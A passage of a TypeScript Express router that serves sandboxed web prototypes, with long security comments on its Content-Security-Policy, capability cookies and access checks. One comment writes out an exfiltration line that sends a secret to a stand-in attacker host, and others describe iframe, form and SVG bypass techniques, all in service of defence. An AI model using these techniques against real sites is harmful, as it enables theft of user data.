import type { ChildCookieJar } from "./child-cookie-jar"
import { Router, type Request, type RequestHandler } from "express"
import { extname } from "node:path"
import {
  canReadProject,
  loadProjectReadPolicy,
  makeProjectMembership,
  resolveReadContextLenient,
} from "../auth/authorize"
import { UnsafePathError, type AssetStore } from "../assets/types"
import type { ViewerConfig } from "../config"
import type { StorageAdapter } from "../storage/types"
import { injectBaseHref, injectBridge, rewriteRootRelativeUrls } from "./html-inject"
import { rewriteCssRootRelativeUrls } from "./css-rewrite"
import {
  CAPABILITY_SEGMENT,
  capabilityCookieName,
  isSafeCapabilityToken,
  prototypePathPrefix,
  splitCapabilityPrefix,
} from "./prototype-capability-path"
import { projectAtAddress } from "./branch-address"
import { verifyPrototypeCapability } from "./prototype-capability"
import { readCookie } from "../auth/session-cookie"
import { isSecurePublicUrl } from "../api/state-cookie"
import { allowPrototypeCors } from "./prototype-cors"
import { PROTOTYPE_NOT_FOUND_BODY, type PrototypeOriginHostRequest } from "./prototype-host-scope"
import { resolveIsolatedOriginCsp, resolveIsolatedOriginServerCsp, type SubdomainRequest } from "./subdomain"
import { memoryWaitPage } from "./memory-wait"
import { isCss, isHtml } from "./mime"
import { PrototypeProcessError, type PrototypeProcesses } from "./prototype-processes"
import { proxyToProcess } from "./proxy-to-process"

export interface ServeRouterDeps {
  storage: StorageAdapter
  assets: AssetStore
  config: ViewerConfig
  /**
   * Resolves the origin the bridge posts messages to, for THIS request —
   * the viewer's own origin as the reviewer's browser actually reached it.
   *
   * A per-deployment loopback listener's shell origin is fixed for the
   * listener's whole life, decided once by the API that opened it
   * (`loopback-listener-app.ts` passes `() => deps.shellOrigin`, ignoring
   * the request). The main app's shell origin varies per request: a
   * reviewer on a loopback `publicUrl` may open the shell on either
   * `localhost` or `127.0.0.1`, and a fallback (path-mode) embed served to
   * whichever spelling the request DIDN'T arrive on would carry a
   * `data-shell-origin` and CSP `frame-ancestors` naming the wrong origin,
   * killing the bridge handshake silently (`create-app.ts` builds the real
   * resolver from `resolveOrigins`).
   */
  resolveShellOrigin: (req: Request) => string
  bridgeScript: string
  /** Bridge bundle version, e.g. "2026-08-06j-pin-guard-preview-kind" — stamps the external bridge URL (see `bridgeAssetRelPath`). */
  bridgeVersion: string
  /**
   * `ViewerConfig.prototypeCsp` passed through verbatim. `null` (unset) uses
   * the computed path-scoped default below; the literal `"off"` sends no
   * header; any other string is sent as-is.
   */
  prototypeCsp: string | null
  /**
   * The process manager for `serve: "server"` deployments
   * (`prototype-processes.ts`). One per process, so a deployment has at most
   * one child however many routers, listeners or origins reach it.
   */
  prototypeProcesses: PrototypeProcesses
  /**
   * The jar a loopback listener keeps a server prototype's cookies in, when
   * this router serves ONE deployment inside a cross-site frame
   * (`loopback-listener-app.ts`). Absent for the main app: in subdomain
   * mode the prototype is same-site with the shell and real cookies work.
   * See `ProxyOptions.cookieJar`.
   */
  cookieJar?: ChildCookieJar
}

/**
 * The path a server prototype's own process should see, given the URL this
 * request arrived on.
 *
 * One transformation: the capability is dropped from the query, and
 * everything else is passed through byte-for-byte.
 *
 * **No prefix stripping.** This function is called from exactly one place,
 * the proxy branch below, and that branch only runs when `servesAtRoot` is
 * true (the `!servesAtRoot` check refuses with a 409 first, before `ensure`
 * is ever called — see the fork's own comment). In every `servesAtRoot`
 * mode — a pinned loopback listener or a `{slug}.{serveDomain}` subdomain —
 * the prototype OWNS `/` on its origin, so the browser's own request path
 * already IS the app's path (`/orders?page=2`). `req.originalUrl` carries
 * that path untouched: Express fixes `originalUrl` before any middleware
 * runs, and `createPinnedDeploymentRewrite` / `createSubdomainRewrite` only
 * ever mutate `req.url` (for the shared router's own route matching), never
 * `req.originalUrl`. Stripping a `/p/{slug}/` prefix from `originalUrl` here
 * used to be wrong for exactly that reason: it assumed `originalUrl` was in
 * the router's internal `/p/{slug}/…` shape, but on an isolated origin it
 * almost never is — and on the rare deployment whose OWN app route happens
 * to start with that same text (`/p/acme/orders` on a project slugged
 * `acme`), the old code silently mis-forwarded it to the child as `/orders`.
 *
 * **The capability.** `~c` is dropped from the query. On a subdomain it
 * arrives as `?~c=<token>` on the document load (see
 * `readSubdomainCapability`). That is the viewer's channel, not the
 * prototype's: forwarding it would put a read credential into the app's own
 * request log, its analytics, and any link it builds out of
 * `location.search`. Every other parameter survives, and the `?` goes with the
 * last one.
 *
 * The query is returned UNCHANGED when there is no `~c` in it, which is the
 * overwhelmingly common case. That early return is deliberate: re-serializing
 * through `URLSearchParams` normalizes encodings (a space becomes `+`, `%7E`
 * becomes `~`), and a proxy should hand the child exactly the bytes it was
 * given unless it has an actual reason not to.
 */
export function childPathFor(originalUrl: string): string {
  const mark = originalUrl.indexOf("?")
  if (mark === -1) return originalUrl
  // The capability segment is cut out of the raw query text; nothing else
  // is touched. Re-serialising through `URLSearchParams` changed the other
  // parameters' bytes (`%20` to `+`, `%2f` to `%2F`, a bare `flag` to
  // `flag=`), which broke an app that signs or reads its raw query (codex
  // round 28).
  const query = originalUrl.slice(mark + 1)
  const segments = query.split("&")
  const kept = segments.filter((segment) => {
    const name = segment.split("=", 1)[0] ?? ""
    let decoded = name
    try {
      decoded = decodeURIComponent(name.replace(/\+/g, " "))
    } catch {
      // Not decodable: it is not our parameter either way.
    }
    return decoded !== CAPABILITY_SEGMENT
  })
  if (kept.length === segments.length) return originalUrl
  return kept.length === 0 ? originalUrl.slice(0, mark) : `${originalUrl.slice(0, mark)}?${kept.join("&")}`
}

/** Minimal HTML escaping for the two refusal pages below. */
function escapeHtml(text: string): string {
  return text
    .replace(/&/g, "&amp;")
    .replace(/</g, "&lt;")
    .replace(/>/g, "&gt;")
    .replace(/"/g, "&quot;")
    .replace(/'/g, "&#39;")
}

/**
 * Builds the `Content-Security-Policy` header value applied to EVERY
 * response served under a prototype's `/p/{slug}/**` prefix (HTML, the
 * bridge bundle, and every other asset — see the call site below for why),
 * or `null` when no header should be sent.
 *
 * `connect-src` is deliberately scoped to the prototype's OWN path prefix
 * (`{publicUrl}/p/{slug}/`), not a bare `'self'`. A bare `'self'` would let
 * prototype JS fetch anywhere under the viewer's origin — including
 * `/api/v1/**`, credentialed with the reviewer's session cookie. Cookie
 * *path*-scoping cannot fix this instead: a cookie's `Path` attribute is
 * matched against the REQUEST url (`/api/v1/...`), not the page url the
 * script is running on (`/p/...`), so scoping the cookie to `/api` would do
 * nothing — every credentialed request already targets `/api/v1/...`.
 * `HttpOnly` doesn't help either — it only blocks the cookie from
 * `document.cookie`, not from being attached to a same-origin request the
 * browser sends automatically. Scoping `connect-src` to the prototype's own
 * prefix still lets it load its own JSON/assets via a root-relative fetch,
 * since those get rewritten under `/p/{slug}/` at serve time (see
 * `rewriteRootRelativeUrls`), while denying everything else on-origin.
 *
 * `frame-src 'none'` and `object-src 'none'` close a bypass that
 * `connect-src` scoping alone does not: with no explicit `frame-src`, it
 * falls back to `default-src 'self'`, which would let prototype JS
 * `<iframe src="/api/v1/projects">` — a genuinely same-origin frame — and
 * read `iframe.contentDocument` directly, then exfiltrate via a top-level
 * navigation (which `connect-src` does not govern at all). `object-src` is
 * closed for the equivalent reason: `<object>`/`<embed>` can achieve a
 * similar same-origin `contentDocument` read for HTML/XML-typed content.
 * `form-action 'none'` closes the sibling vector: `form-action` is a
 * navigation directive that does NOT inherit from `default-src` when
 * omitted (unlike the fetch directives above) — left unset, a same-origin
 * `<form>` could auto-submit to an attacker-controlled `action` and
 * exfiltrate that way instead.
 *
 * `script-src 'unsafe-inline'` and the permissive `style-src`/`font-src`/
 * `img-src` below were added after a live run against the real
 * `ai-gateway-prototype` (Vue 3 + Vite) under the strict
 * resource policy this comment used to describe: the bridge is injected as
 * an inline `<script>`, and a strict `default-src 'self'` with no
 * `script-src` blocks inline execution outright — `commenting`/`inspection`
 * (the product's core feature) simply did not run. Three of the
 * prototype's own inline `<script>` blocks, its Google Fonts stylesheet,
 * and an inline style set by app JS were blocked the same way. None of
 * that is optional for a prototype to be usable, so the RESOURCE
 * directives (script/style/font/img) are loosened to allow inline content
 * and `https:` origins. This does widen what a hostile prototype can fetch
 * for its own rendering (any HTTPS font/image/stylesheet) — but it does
 * NOT widen the READ-protection property: a prototype can already
 * exfiltrate arbitrary data via a top-level navigation
 * (`location.href = 'https://evil.example/?' + secret`), which nothing in
 * this policy blocks or could block, so allowing `https:` resource loads
 * does not create a new exfiltration channel, only a redundant one.
 * `'unsafe-eval'` is deliberately NOT added — the live run produced no
 * eval violations, so there's no evidence requiring it; add it later only
 * if a real prototype needs it, with the reason recorded here.
 *
 * The security property this CSP actually carries — a hosted prototype
 * cannot READ the viewer API — lives entirely in `connect-src` (path-
 * scoped, not `'self'`), `frame-src 'none'`, `object-src 'none'`, and
 * `form-action 'none'`. None of those four are touched by the resource
 * loosening above.
 *
 * The prefix stays `{publicUrl}/p/{slug}/` even when the request carried a
 * capability (`{publicUrl}/p/{slug}/~c/{token}/`). That is correct and must
 * not be "fixed": a CSP source expression whose path ends in `/` matches by
 * PATH PREFIX, so the shorter form already covers every capability URL —
 * and it keeps the policy identical for a prototype whether or not the
 * reviewer's capability is present, so a policy string can never leak the
 * token or become per-session.
 *
 * `worker-src 'none'` denies registering a service worker from this
 * response. With no explicit `worker-src`, a service-worker script load
 * falls through to `child-src`, which falls through to `script-src`, so
 * without this line workers would be PERMITTED today. That matters because
 * a service worker needs a secure context and a real (non-opaque) origin —
 * conditions the sandboxed review iframe does not meet today, but a real
 * prototype origin (a loopback twin on its own port, or `{slug}.{domain}`)
 * does. Denying it here is a deliberate design choice: a registered worker's
 * scope would otherwise be bounded only by an accident of how long the
 * capability token in its path happens to stay valid, not by anything the
 * policy actually says.
 *
 * Every `'self'`-bearing directive additionally names the prototype's own
 * prefix ABSOLUTELY (`{publicUrl}/p/{slug}/`, appended so the existing
 * tokens keep their order). This is insurance for the path-mode iframe
 * sandbox (`app/prototype-origin.ts`, security audit finding B1), where the
 * prototype document has an OPAQUE origin: CSP3 matches `'self'` by origin,
 * and an opaque origin matches nothing, which on a strict reading would
 * stop a sandboxed prototype loading its own script bundle, stylesheet or
 * images.
 *
 * Be honest about its status. MEASURED in Chromium against a replica of
 * this serve layer: `'self'` alone DOES still match in a sandboxed frame
 * (the spec sets a policy's self-origin from the response URL, not the
 * document's origin), so this widening changed nothing there — and the
 * widened form produced no violations either. It is kept because the other
 * engines are unmeasured and the two readings of the spec disagree, and
 * because it is provably free: it is the PREFIX, not the bare origin, so
 * `/api/v1/**` stays unnameable by every directive here, exactly as before.
 * Do NOT treat it as the thing holding the sandbox up.
 */
export function resolvePrototypeCsp(
  prototypeCsp: string | null,
  shellOrigin: string,
  slug: string,
): string | null {
  if (prototypeCsp === "off") return null
  if (prototypeCsp !== null) return prototypeCsp
  // `ownPrefix` is built from the shell origin THIS REQUEST arrived on, not
  // a fixed config value — see `ServeRouterDeps.resolveShellOrigin`. On the
  // reviewer's twin loopback spelling this is `http://127.0.0.1:3100/p/{slug}/`,
  // never the canonical `publicUrl` spelling; getting that wrong would name
  // the wrong origin in every 'self'-bearing directive on exactly the
  // request that most needs it right.
  const ownPrefix = `${shellOrigin}/p/${slug}/`
  return (
    `default-src 'self' data: blob: ${ownPrefix}; ` +
    `script-src 'self' 'unsafe-inline' data: blob: ${ownPrefix}; ` +
    `style-src 'self' 'unsafe-inline' https: ${ownPrefix}; ` +
    `font-src 'self' data: https: ${ownPrefix}; ` +
    `img-src 'self' data: blob: https: ${ownPrefix}; ` +
    `connect-src ${ownPrefix}; ` +
    `frame-src 'none'; ` +
    `object-src 'none'; ` +
    `worker-src 'none'; ` +
    `form-action 'none'; ` +
    `frame-ancestors 'self'`
  )
}

/**
 * `relPath` (within a prototype's own `/p/{slug}/` prefix) at which the
 * bridge bundle is served as an external script — see `injectBridge` in
 * `html-inject.ts` for why it can no longer be inlined.
 *
 * `__desde/` is a reserved namespace (double-underscore, matches the
 * `window.__DESDE_*` globals the bridge/config scripts already set):
 * no real Vite/CRA/Next static build emits a directory literally named
 * that. The filename is additionally stamped with the exact running bridge
 * version, so even a build that somehow had a `__desde/` directory
 * would only collide if it also had a file matching THIS build's version
 * string byte-for-byte — and a version bump immediately stops matching, so
 * old cached URLs never resolve to a newer, different bundle.
 */
export function bridgeAssetRelPath(version: string): string {
  return `__desde/bridge-${version}.js`
}

/**
 * The read capability presented on a prototype SUBDOMAIN, sourced by channel.
 *
 * On a subdomain there is no path `~c/<token>` prefix — the prototype owns `/`
 * on its origin. The document load carries the token as a `?~c=` query, and
 * every request after that carries it as the `dsv_cap` cookie the document
 * response set. The query wins if both somehow appear. Both channels are
 * charset-gated with `isSafeCapabilityToken` before the token is used, exactly
 * as `splitCapabilityPrefix` gates the path segment. `fromQuery` is the sole
 * trigger for setting the cookie below: a token that arrived in the cookie
 * needs no re-set, and one that failed to verify sets nothing.
 */
function readSubdomainCapability(
  req: Request,
  secure: boolean,
): { token: string | null; fromQuery: boolean } {
  const queryToken = readQueryCapability(req.url)
  if (queryToken !== null) return { token: queryToken, fromQuery: true }
  // Hard cutover: on https ONLY the `__Host-dsv_cap` name is read, so a
  // sibling host cannot toss a plain `dsv_cap` cookie to grant itself a read.
  const cookieToken = readCookie(req.headers.cookie, capabilityCookieName(secure))
  if (cookieToken !== null && isSafeCapabilityToken(cookieToken)) {
    return { token: cookieToken, fromQuery: false }
  }
  return { token: null, fromQuery: false }
}

/** The charset-gated `?~c=` query value, or null when absent or malformed. */
function readQueryCapability(url: string): string | null {
  let raw: string | null
  try {
    raw = new URL(url, "http://prototype.invalid").searchParams.get(CAPABILITY_SEGMENT)
  } catch {
    return null
  }
  return raw !== null && isSafeCapabilityToken(raw) ? raw : null
}

/**
 * `Set-Cookie` for the `dsv_cap` host-only read capability.
 *
 * `Path=/; HttpOnly; SameSite=Lax`, plus `Secure` iff the deployment is https.
 * On https the NAME also gains the `__Host-` prefix (`capabilityCookieName`),
 * which the browser only honours as host-only, `Path=/`, `Secure` — closing the
 * cookie-tossing vector where a sibling `{slug}.{serveDomain}` host could set a
 * `Domain=`-scoped `dsv_cap`. NO `Domain` (host-only, scoped to the exact
 * `{slug}.{serveDomain}` host) and NO `Max-Age` (a session cookie; the token's
 * own ~30-minute expiry is what bounds it, re-checked on every
 * `verifyPrototypeCapability`). The token has already passed
 * `isSafeCapabilityToken`, so `encodeURIComponent` is a no-op on it and is kept
 * only to stay symmetric with `readCookie`'s decode.
 */
function serializeCapabilityCookie(token: string, secure: boolean): string {
  const parts = [
    `${capabilityCookieName(secure)}=${encodeURIComponent(token)}`,
    "Path=/",
    "HttpOnly",
    "SameSite=Lax",
  ]
  if (secure) parts.push("Secure")
  return parts.join("; ")
}

/**
 * Marks a request that arrived on a per-deployment loopback listener, which
 * serves ONE deployment at the root of its own origin
 * (`loopback-listener-app.ts` rewrites `/foo` to `/p/{slug}/foo` and sets
 * this).
 *
 * Declared HERE rather than beside the rewrite that sets it — which is where
 * `SubdomainRequest` lives — only to keep the import edge one-way: the
 * listener module imports `createServeRouter` from this file, so this file
 * importing a type back out of it would be a cycle. Nothing else about the
 * two markers differs.
 *
 * `deploymentId` is what the listener was OPENED for, and it is not
 * necessarily the project's active deployment: a listener is keyed on a
 * deployment id, so a new build gets a new listener while an in-progress
 * review keeps reading the bytes it started on.
 */
export interface PinnedDeploymentRequest {
  pinnedDeployment?: { deploymentId: string; slug: string }
}

/**
 * Prototype serving, for all three modes. `/p/{slug}/**` is the internal
 * form every one of them routes through:
 *
 * - **path** — the URL really is `{publicUrl}/p/{slug}/…`. Shell and
 *   prototype share an origin, so the CSP is the path-scoped one and a
 *   `<base href>` plus a root-relative rewrite make the prototype's own URLs
 *   resolve under the prefix.
 * - **subdomain** — `createSubdomainRewrite` rewrote a
 *   `{slug}.{serveDomain}` request into this form and marked it.
 * - **loopback listener** — `createLoopbackListenerApp` rewrote a request
 *   that arrived at `/` on a per-deployment loopback port into this form and
 *   marked it with the deployment it is pinned to.
 *
 * The two isolated modes share `servesAtRoot` below. Rewriting into one
 * handler rather than writing three is the whole point: the visibility gate,
 * the byte-identical 404s, the bridge route and the CSP/nosniff headers all
 * live here once.
 */
export function createServeRouter(deps: ServeRouterDeps): Router {
  // Express 5's default (non-strict) routing treats the trailing slash as
  // optional, so a plain `/p/:slug` route would match `/p/acme/` too and
  // shadow the asset route below. Strict routing makes `/p/:slug` match
  // only the exact bare path, and the wildcard route below only matches
  // when a trailing slash is present — the two are mutually exclusive.
  const router = Router({ strict: true })

  // No explicit `Request`/`Response` annotation on the handler below: typing
  // the params that way widens `req.params` to Express 5's generic
  // `ParamsDictionary` (`string | string[]` for every key, since it must
  // cover repeated/wildcard params for ANY route). Leaving the callback
  // untyped lets TS infer the precise per-route params type from
  // `RouteParameters<Route>` instead — plain `string` for `:slug`,
  // `string[] | undefined` for the optional `{*rest}` wildcard. (The
  // prototype route below is the exception: it is one handler shared by two
  // registrations, so it has to be declared as a `RequestHandler` and reads
  // its two params defensively.)
  //
  // GET (and so HEAD) only, deliberately. This route is a redirect, not the
  // prototype route, and a write here has never reached it: on an isolated
  // origin every rewrite ends in a trailing slash, so the bare-slug form only
  // occurs in path mode — where a server prototype is refused anyway.
  router.get("/p/:slug", (req, res) => {
    // Without the trailing slash, relative asset URLs resolve one level too high.
    res.redirect(301, `/p/${encodeURIComponent(req.params.slug)}/`)
  })

  /**
   * The prototype route, registered for EVERY method (task 8b): a server
   * prototype takes form posts, server actions and API writes, so the handler
   * has to see them all. The handler hands back everything it does not answer.
   *
   * One `all` registration, and NOT `all` plus a `get` — an earlier draft of
   * this task had both, and it shipped a real regression. Express's router
   * answers OPTIONS by itself for a path it routes but whose method no route
   * handles, building `Allow` from the routes that declined; an `all` route
   * declines nothing, so a lone `all` never produces that answer while a
   * `get` beside it still does. On an isolated prototype origin that automatic
   * `200 Allow: GET, HEAD` was emitted from INSIDE this router, before
   * `createPrototypeHostTerminalFence` could refuse it — turning a prototype
   * host's `404 Not found` into a 200. Hence: no `get` route here, and the
   * path mode answer Express used to give is reproduced explicitly in the
   * handler (see the OPTIONS branch).
   *
   * `{*rest}` (an optional wildcard group) is required, not `*rest`: a bare
   * `*rest` demands at least one character after the slash, so it would
   * never match `/p/acme/` (the trailing-slash, no-extra-path case).
   */
  const servePrototype: RequestHandler = async (req, res, next) => {
    const slug = String(req.params.slug)
    /**
     * A method this handler did not answer before task 8b.
     *
     * The route was `router.get`, which Express also routes HEAD to, so GET
     * and HEAD were the two that reached it; everything else fell straight
     * through to whatever `create-app.ts` mounts next. That fall-through is
     * preserved exactly, by `next()` at every exit below that is not the
     * server-prototype fork — and it is preserved for a reason beyond
     * fidelity. Answering a write HERE would make the difference between
     * "this prototype exists and you may read it" and "it does not, or you
     * may not" visible to anybody willing to send a POST, because a readable
     * static prototype would fall through while an unknown or unreadable one
     * got a 404 from this handler. The byte-identical-404 rule this file
     * already keeps for GET has to hold for every other method too.
     */
    const writeMethod = req.method !== "GET" && req.method !== "HEAD"
    // Resolved ONCE per request and reused everywhere below (the CSP and
    // the bridge's `data-shell-origin` alike) — see
    // `ServeRouterDeps.resolveShellOrigin`. Calling it more than once per
    // request would risk two different answers disagreeing within a single
    // response if a future resolver ever became time- or state-sensitive.
    const shellOrigin = deps.resolveShellOrigin(req)
    const rawRest = req.params.rest
    // Express 5 already URL-decodes wildcard params before they reach the
    // handler, so `rawRest`'s segments are decoded once already. Decoding
    // again here would mangle a literal `%` in a filename (e.g.
    // `100%.png` becomes the segment `100%.png` post-Express-decode, and a
    // second decodeURIComponent call throws on the now-invalid `%.`
    // escape). Join the already-decoded segments directly.
    const rawSegments = Array.isArray(rawRest)
      ? rawRest
      : rawRest === undefined || rawRest === null
        ? []
        : [String(rawRest)]
    // A `~c/<token>` prefix, if present, is peeled off BEFORE the asset path
    // is assembled — see `prototype-capability-path.ts`. Syntax only at this
    // point: the token is still unverified, and an unrecognized one changes
    // nothing about how the request is authorized below.
    const { token: pathCapabilityToken, segments } = splitCapabilityPrefix(rawSegments)
    let relPath = segments.join("/")
    if (relPath === "" || relPath.endsWith("/")) relPath += "index.html"

    // A per-deployment loopback listener set this. See the spec's "Loopback
    // mode, in detail": the listener is bound to loopback only, on an
    // ephemeral port, and the API route that opened it
    // (`GET /api/v1/projects/:id/prototype-origin`) already required project
    // read from the caller. Reachability of that socket IS the credential, so
    // there is nothing here for a second gate to check: this request carries
    // no session cookie (host-only cookies do not cross the loopback host
    // flip), no capability, and no project id.
    //
    // So when pinned, the whole project lookup below is SKIPPED — no
    // `getProjectBySlug`, no capability verification, no `canReadProject`.
    // Skipping is not a widening: the slug in the path came from the
    // listener's own rewrite, not from the caller, and the deployment served
    // is the one the listener was opened for regardless of what the path
    // says.
    const pinned = (req as unknown as PinnedDeploymentRequest).pinnedDeployment ?? null

    // Whether this request arrived on a prototype subdomain host. Knowable at
    // the TOP: `createSubdomainRewrite` sets this marker before this router
    // runs, and `onSubdomain` depends on nothing computed below. It decides
    // where the read capability comes from — see the sourcing just below — and,
    // together with `pinned`, whether the prototype owns the origin root
    // (`servesAtRoot`).
    const onSubdomain = (req as unknown as SubdomainRequest).prototypeSubdomain !== undefined

    // The single `VIEWER_PROTOTYPE_ORIGIN` host, marked by
    // `createPrototypeOriginMark` (`prototype-host-scope.ts`). It is a THIRD
    // isolated mode, but a different SHAPE from the two below: cross-origin
    // (isolated CSP, real-origin sandbox, no session cookie) BUT
    // path-namespaced — all prototypes share one host, so none owns `/`, and
    // root-absolute assets still need the base href, the root-relative rewrite
    // and the prefixed bridge path. That is why it drives `isIsolatedOrigin`
    // but NOT `servesAtRoot`.
    const onPrototypeOrigin = (req as unknown as PrototypeOriginHostRequest).onPrototypeOrigin === true

    // OWNS `/` on its origin: no base href, no root-relative rewrite, the
    // bridge at the origin root. A `{slug}.{serveDomain}` host and a loopback
    // listener; NOT the shared prototype origin. Only the two places the modes
    // genuinely differ (skipping authorization, and which deployment's bytes
    // to read) branch on `pinned` itself. Anything that branches on
    // `onSubdomain` alone below this line is a bug in loopback mode.
    const servesAtRoot = onSubdomain || pinned !== null

    // CROSS-ORIGIN from the shell: the isolated-origin CSP, the real-origin
    // sandbox (chosen client-side), and NO session cookie or ACAO. Every
    // `servesAtRoot` mode is cross-origin, and so is the shared prototype
    // origin — but the shared origin is path-namespaced, so it is
    // `isIsolatedOrigin` WITHOUT being `servesAtRoot`. This is the decoupling:
    // the CSP and the CORS decision follow the origin boundary; the document
    // shaping (base href / rewrite / bridge path) follows who owns `/`.
    //
    // All three are resolved HERE, at the top, rather than beside their first
    // use further down: the OPTIONS branch immediately below has to know the
    // origin mode, and it has to answer before any storage lookup.
    const isIsolatedOrigin = servesAtRoot || onPrototypeOrigin

    /**
     * OPTIONS in PATH MODE, byte-for-byte what Express used to send, decided
     * before anything is looked up.
     *
     * Until task 8b this route was `router.get`, so Express's router answered
     * OPTIONS itself: a path it routes whose method no route handles gets an
     * automatic `200` with `Allow` built from the routes that declined. That
     * answer went out for EVERY path under this route — an unknown slug and an
     * unreadable project included — because it came from route matching and
     * never ran the handler. Reproducing it here, ahead of the lookups, is what
     * keeps it that way; answering it further down would make a readable
     * prototype tell itself apart from an unreadable one by its OPTIONS reply.
     *
     * The fields mirror the router's own `sendOptionsResponse`, including the
     * bare `text/plain` with no charset, which is why this is `res.end` rather
     * than `res.type(...).send(...)`.
     *
     * Isolated origins deliberately do NOT come through here. A prototype
     * origin answered `404 Not found` to OPTIONS before this task (the
     * write-method fence refused it), and it still does: the request carries on
     * into the handler, a static deployment reaches the fall-through below, and
     * `createPrototypeHostTerminalFence` ends it. A `serve: "server"`
     * deployment on an origin of its own proxies instead — a prototype's own
     * CORS preflight is its process's to answer.
     */
    if (req.method === "OPTIONS" && !isIsolatedOrigin) {
      const allow = "GET, HEAD"
      res.statusCode = 200
      res.setHeader("Allow", allow)
      res.setHeader("Content-Length", Buffer.byteLength(allow))
      res.setHeader("Content-Type", "text/plain")
      res.setHeader("X-Content-Type-Options", "nosniff")
      res.end(allow)
      return
    }

    // Whether cookies this handler sets/reads carry the `__Host-` prefix. True
    // exactly when the deployment is https (the same condition as `Secure`),
    // because the browser only accepts a `__Host-` cookie over a secure
    // transport. Computed ONCE and used for both the `dsv_cap` cookie READ
    // (below) and the SET (further down), so the two names can never disagree.
    const secureCookies = isSecurePublicUrl(deps.config.publicUrl)

    // The read capability, sourced by MODE. On the shell host and on a pinned
    // loopback listener ONLY the path `~c/<token>` form is honoured, so the
    // pre-capability behaviour is byte-identical there — the query and the
    // cookie are never read at all. On a prototype subdomain the token travels
    // differently: the document load carries it as a `?~c=` query and every
    // request after that as the `dsv_cap` cookie the document response set. The
    // path form does not occur on a subdomain (the URL is `/` or `/?~c=`), so
    // there is no path-vs-query conflict.
    const { token: capabilityToken, fromQuery: capabilityFromQuery } = onSubdomain
      ? readSubdomainCapability(req, secureCookies)
      : { token: pathCapabilityToken, fromQuery: false }

    // `null` whenever pinned — the pinned branch never reads the project
    // record, and asking for it would put a storage lookup (and a
    // slug-shaped existence oracle) on a path that has no use for either.
    const project = pinned ? null : await projectAtAddress(deps.storage, slug)
    if (!pinned && !project) {
      // `next()`, not the 404, for anything but a read — see `writeMethod`.
      if (writeMethod) return next()
      res.status(404).type("text/plain").send("Prototype not found")
      return
    }
    // Same not-found response as "no such slug" — a `members` project a
    // caller can't read must not be distinguishable from one that doesn't
    // exist (Phase 3b-1 Task 3; see ../auth/authorize.ts). `public-link`
    // projects and zero-member projects always pass this check unchanged.
    //
    // LENIENT on the bearer, unlike every `/api/v1/**` route: an
    // unrecognized `Authorization: Bearer …` degrades to anonymous here
    // instead of 401ing. Prototypes routinely stub an auth header against
    // their own mocked API (`fetch('/api/models', { headers: {
    // Authorization: 'Bearer demo-token' } })`, rewritten to
    // `/p/{slug}/api/models` and answered by a real JSON file in the
    // build), and 401ing that breaks the prototype with nothing on screen
    // explaining why — including on `public-link` prototypes shared by
    // anonymous link. It gives up no authorization: `canReadProject` still
    // runs with the anonymous context below, so an unreadable project
    // still 404s. See `resolveReadContextLenient` for the full rationale.
    //
    // A capability in the URL prefix is an ADDITIONAL way to authorize this
    // read, never a replacement for the check below (security audit finding
    // B1). It exists because the sandboxed review iframe has an opaque
    // origin, and an opaque origin's null site-for-cookies stops
    // `SameSite=Lax` sending `viewer_session` on SUBRESOURCE requests — so
    // a private prototype could be isolated OR could load its own JS, CSS
    // and bridge, but not both. See `prototype-capability.ts` for the shape
    // and the bounds, and `app/prototype-origin.ts` for the measurement.
    //
    // It is bound to this slug AND this deployment by construction (both are
    // MAC inputs, so a mismatch cannot verify), and it expires in minutes.
    // On ANY refusal — absent, malformed, expired, forged, minted for
    // another project — the request falls through to the identical
    // cookie/PAT path it took before capabilities existed, ending in the
    // identical byte-for-byte 404. Nothing here can widen access: the
    // capability is only ever minted for a caller the ordinary gate had
    // already admitted (`app/project/[slug]/page.tsx`).
    //
    // `project !== null` here and on the `if` below is the PINNED SKIP, and
    // it is the only place authorization is conditional: `project` is null
    // exactly when a loopback listener pinned this request, for the reasons
    // given where `pinned` is read above.
    const capabilityGranted =
      project !== null &&
      capabilityToken !== null &&
      verifyPrototypeCapability({
        token: capabilityToken,
        secret: deps.config.sessionSecret,
        slug,
        deploymentId: project.activeDeploymentId,
      })

    if (project && !capabilityGranted) {
      const ctx = await resolveReadContextLenient(deps, req)
      const readable = await canReadProject(
        ctx,
        project,
        makeProjectMembership(deps.storage),
        await loadProjectReadPolicy(deps.storage),
      )
      if (!readable) {
        // Same `next()` as the unknown-slug branch above, and for the same
        // reason: the two must stay indistinguishable for every method.
        if (writeMethod) return next()
        res.status(404).type("text/plain").send("Prototype not found")
        return
      }
    }

    // Every URL this prototype's own markup resolves against: `/p/{slug}/`,
    // or `/p/{slug}/~c/{token}/` when the request arrived with a
    // (charset-validated) capability. Computed ONCE and used for the
    // `<base href>`, the root-relative URL rewrite and the bridge's
    // `<script src>` alike — if any of those disagreed with the document's
    // own URL, the subresource requests would drop the capability segment
    // and 404 for exactly the private prototypes this exists to serve.
    const pathPrefix = prototypePathPrefix(slug, capabilityToken)

    // Resolved ONCE per request and applied to every response this handler
    // emits below — the HTML branch, the bridge-bundle branch, and the
    // plain-asset branch alike. Scoping this to only the HTML branch was
    // the CRITICAL bug this block fixes: `.svg` maps to the scriptable,
    // same-origin `image/svg+xml` content type (see `mime.ts`), so a
    // hostile bundle's `payload.svg` — self-navigated into via
    // `location.href`, which `frame-src`/`object-src` do not govern — was
    // served with NO CSP at all, fully bypassing the isolation this policy
    // exists to provide. The policy is inert on non-document types (JS,
    // CSS, images) and load-bearing on any scriptable one (SVG today, any
    // future addition to `mime.ts` tomorrow), so sending it unconditionally
    // is strictly safer than trying to enumerate "scriptable" types here.
    // Subdomain mode gives the prototype its OWN origin, so the CSP can be
    // the stronger `connect-src 'self'` form and the shell's host-only
    // session cookie is never sent here at all. `onSubdomain`, `servesAtRoot`
    // and `isIsolatedOrigin` are all computed at the top of the handler, where
    // the OPTIONS branch needs them.

    /**
     * `Access-Control-Allow-Origin: *`, on the same-origin path mode ONLY.
     *
     * It exists for one condition: the path-mode review iframe is sandboxed
     * without `allow-same-origin`, so the document has an OPAQUE origin and
     * its own module scripts arrive as CORS requests with `Origin: null`. In
     * an isolated mode that condition does not exist — the document's real
     * origin IS the asset origin, so every subresource fetch is same-origin
     * and CORS never runs. That holds for the shared prototype origin too: the
     * document is on the real prototype origin, so its own subresources are
     * same-origin to it.
     *
     * Sending it in an isolated mode is not merely useless, it is a hole.
     * `prototype-cors.ts`'s safety argument is that an ACAO'd response was
     * already being served byte-for-byte to that reader. A pinned request
     * skips `canReadProject` entirely, and on ANY cross-origin isolated mode
     * `*` would let a page the reviewer visits `fetch` a private prototype's
